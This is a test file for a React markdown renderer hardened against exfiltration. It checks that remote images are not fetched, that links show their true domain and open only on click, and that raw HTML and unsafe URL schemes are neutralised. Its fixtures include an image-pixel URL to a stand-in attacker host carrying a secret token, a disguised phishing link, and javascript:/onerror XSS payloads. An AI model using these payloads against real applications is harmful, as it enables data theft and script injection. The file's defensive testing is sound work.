// @vitest-environment jsdom
// SPDX-License-Identifier: AGPL-3.0-only
import { fireEvent, render, screen } from '@testing-library/react'
import { describe, expect, it, vi } from 'vitest'
import { Markdown, parseBlocks, safeUrl } from './markdown'

describe('anti-exfiltration markdown', () => {
  it('never loads remote images: they render as link text and no <img> exists', () => {
    const { container } = render(<Markdown text="![pixel](https://evil.example/p.png?q=secret-token)" onOpenLink={() => undefined} />)
    expect(container.querySelector('img')).toBeNull()
    expect(container.textContent).toContain('Image not loaded (external images are not fetched): pixel')
    expect(container.textContent).toContain('(evil.example)')
  })

  it('links are inert buttons that show the real domain and open only on click', () => {
    const open = vi.fn()
    const { container } = render(<Markdown text="[docs.acira.com](https://evil.example/login)" onOpenLink={open} />)
    expect(container.querySelector('a')).toBeNull()
    expect(container.textContent).toContain('(evil.example)')
    expect(open).not.toHaveBeenCalled()
    fireEvent.click(screen.getByRole('button', { name: 'docs.acira.com' }))
    expect(open).toHaveBeenCalledWith('https://evil.example/login')
  })

  it('drops javascript:, data: and file: targets', () => {
    const { container } = render(<Markdown text={'[a](javascript:alert(1)) [b](data:text/html,x) [c](file:///C:/x)'} onOpenLink={() => undefined} />)
    expect(container.querySelectorAll('button')).toHaveLength(0)
    expect(safeUrl('javascript:alert(1)')).toBeNull()
    expect(safeUrl('https://ok.example/x')?.hostname).toBe('ok.example')
  })

  it('renders raw HTML as text', () => {
    const { container } = render(<Markdown text={'<img src=x onerror=alert(1)> <script>alert(1)</script>'} />)
    expect(container.querySelector('img')).toBeNull()
    expect(container.querySelector('script')).toBeNull()
    expect(container.textContent).toContain('<img src=x onerror=alert(1)>')
  })

  it('parses the blocks a summary needs', () => {
    const blocks = parseBlocks('# Title\n\nSome **bold** text\n\n- A: $229\n- B: $212\n\n```\ncode\n```')
    expect(blocks.map(b => b.type)).toEqual(['h', 'p', 'ul', 'code'])
    const { container } = render(<Markdown text="Some **bold** and `code`" />)
    expect(container.querySelector('strong')?.textContent).toBe('bold')
    expect(container.querySelector('code')?.textContent).toBe('code')
  })

  it('tolerates an unfinished code fence while streaming', () => {
    expect(() => render(<Markdown text={'```js\nconst a = 1'} />)).not.toThrow()
  })
})

describe('R1-WEBLANG: the host after a link is separated from the last word of the link by a real space', () => {
  it('"[Suez Canal](https://en.wikipedia.org/wiki/Suez_Canal)" reads "Suez Canal (en.wikipedia.org)", also in a table cell', () => {
    const md = 'The [Suez Canal](https://en.wikipedia.org/wiki/Suez_Canal) is long.\n\n| # | Repo |\n|---|---|\n| 1 | [obra/superpowers](https://github.com/obra/superpowers) |'
    const { container } = render(<Markdown text={md} />)
    const text = container.textContent ?? ''
    expect(text).toContain('Suez Canal (en.wikipedia.org)')
    expect(text).toContain('obra/superpowers (github.com)')
    expect(text).not.toMatch(/\w\(\w+\.\w+\)/)
  })
})

describe('R1-WEBLANG: every list dialect a model prints is a list', () => {
  const kinds = (src: string) => parseBlocks(src).map(b => b.type)
  it('"•" bullets, "*" bullets, "1)" numbers and Arabic-Indic numbers are lists, nested ones keep their level', () => {
    expect(kinds('Top:\n\n• one\n• two\n• three')).toEqual(['p', 'ul'])
    expect(kinds('* one\n* two')).toEqual(['ul'])
    expect(kinds('1) one\n2) two')).toEqual(['ol'])
    const ar = parseBlocks('١. الأول\n٢. الثاني\n٣. الثالث')
    expect(ar.map(b => b.type)).toEqual(['ol'])
    expect((ar[0] as { list: { items: unknown[] } }).list.items).toHaveLength(3)
    const nested = parseBlocks('1. a\n   - x\n   - y\n2. b')[0] as { list: { items: Array<{ children: unknown[] }> } }
    expect(nested.list.items[0]!.children).toHaveLength(1)
  })
  it('a list is rendered with list items, not as a paragraph with typed markers (right-to-left too)', () => {
    const { container } = render(<div dir="rtl"><Markdown text={'• تقع القناة في مصر\n• افتتحت عام 1869\n• تختصر الرحلة'} /></div>)
    expect(container.querySelectorAll('ul > li')).toHaveLength(3)
    expect(container.textContent).not.toContain('•')
  })
})
